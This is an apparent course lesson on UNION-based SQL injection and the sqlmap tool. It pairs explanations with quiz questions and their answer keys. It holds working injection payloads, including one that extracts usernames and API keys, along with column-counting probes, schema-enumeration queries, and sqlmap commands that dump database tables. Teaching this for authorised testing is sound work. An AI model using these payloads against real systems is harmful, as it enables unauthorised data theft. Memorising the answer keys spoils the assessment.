---
kind: lesson
stable_key: white-hat-hacking/sql-injection/union-and-sqlmap
course: white-hat-hacking
section: sql-injection
section_title: 'Chapter 3: SQL Injection'
section_position: 3
title: UNION Attacks and sqlmap
position: 1
estimated_minutes: 25
source:
  - PortSwigger - SQL injection UNION attacks
  - sqlmap user manual (github.com/sqlmapproject/sqlmap/wiki)
---

## UNION SELECT: read any table

`UNION` joins the results of two queries. If the vulnerable query shows its
results on the page, you append your own `SELECT`:

```sql
SELECT name, price FROM products WHERE name LIKE '%x' UNION SELECT username, api_key FROM users-- %'
```

Two rules:

1. Both sides must return the **same number of columns**.
2. Column types must be compatible (strings where the page prints strings).

Find the column count first:

```text
' ORDER BY 1--      works
' ORDER BY 2--      works
' ORDER BY 3--      error  -> the query has 2 columns
' UNION SELECT NULL,NULL--   also works for counting
```

```knowledge-check
{ "questions": [
  { "id": "whh-union-cols-q1", "type": "mcq",
    "prompt": "' ORDER BY 4-- works but ' ORDER BY 5-- errors. How many columns must your UNION SELECT have?",
    "options": [{"id":"a","text":"3"},{"id":"b","text":"4"},{"id":"c","text":"5"},{"id":"d","text":"Any number"}],
    "correct": "b",
    "explanation": "Ordering by column 5 fails because it doesn't exist. The query returns 4 columns, so the UNION needs 4." }
] }
```

## Map the database

Once UNION works, ask the database about itself:

| Database | List tables | Version |
|----------|-------------|---------|
| MySQL / MariaDB | `SELECT table_name FROM information_schema.tables` | `@@version` |
| PostgreSQL | `information_schema.tables` | `version()` |
| SQL Server | `information_schema.tables`, `sys.tables` | `@@version` |
| SQLite | `SELECT name FROM sqlite_master WHERE type='table'` | `sqlite_version()` |
| Oracle | `SELECT table_name FROM all_tables` (needs `FROM dual` everywhere) | `v$version` |

Then columns (`information_schema.columns WHERE table_name='users'`, or the
`sql` column of `sqlite_master`), then data.

```knowledge-check
{ "questions": [
  { "id": "whh-union-schema-q1", "type": "mcq",
    "prompt": "You have UNION injection on a SQLite app. Which query lists the tables?",
    "options": [{"id":"a","text":"SELECT table_name FROM all_tables"},{"id":"b","text":"SELECT name FROM sqlite_master WHERE type='table'"},{"id":"c","text":"SHOW TABLES"},{"id":"d","text":"SELECT * FROM sys.tables"}],
    "correct": "b",
    "explanation": "SQLite keeps its schema in sqlite_master. all_tables is Oracle, sys.tables is SQL Server, SHOW TABLES is a MySQL statement, not usable in a UNION." }
] }
```

## sqlmap: automation, used carefully

sqlmap detects and exploits SQL injection automatically:

```bash
sqlmap -u "http://10.10.0.7/search?q=chai" --batch            # test the q parameter
sqlmap -u "http://10.10.0.7/search?q=chai" --batch --dbs      # list databases
sqlmap -u "..." --batch -D shop -T users --dump               # dump a table
sqlmap -u "http://10.10.0.7/login" --data "username=a&password=b" --batch
sqlmap -r request.txt --batch                                  # a request saved from Burp
```

Professional cautions:

- `--dump` on production copies real personal data to your laptop. Dump only
  what you need, or just prove with `--count` and column names.
- `--risk 3` and `--level 5` send payloads that can modify data (`OR` in an
  `UPDATE`). Keep defaults unless the client agreed.
- Understand the manual technique first; interviews and OSCP-style exams
  check that you can do it by hand.

```knowledge-check
{ "questions": [
  { "id": "whh-union-sqlmap-q1", "type": "mcq",
    "prompt": "Why is sqlmap --risk 3 dangerous on a production app?",
    "options": [{"id":"a","text":"It is slower"},{"id":"b","text":"It adds OR-based payloads that can hit UPDATE/DELETE statements and change or wipe many rows"},{"id":"c","text":"It disables --batch"},{"id":"d","text":"It only works on Oracle"}],
    "correct": "b",
    "explanation": "An OR 1=1 that lands in an UPDATE's WHERE clause updates every row. Higher risk levels use exactly those payloads." }
] }
```
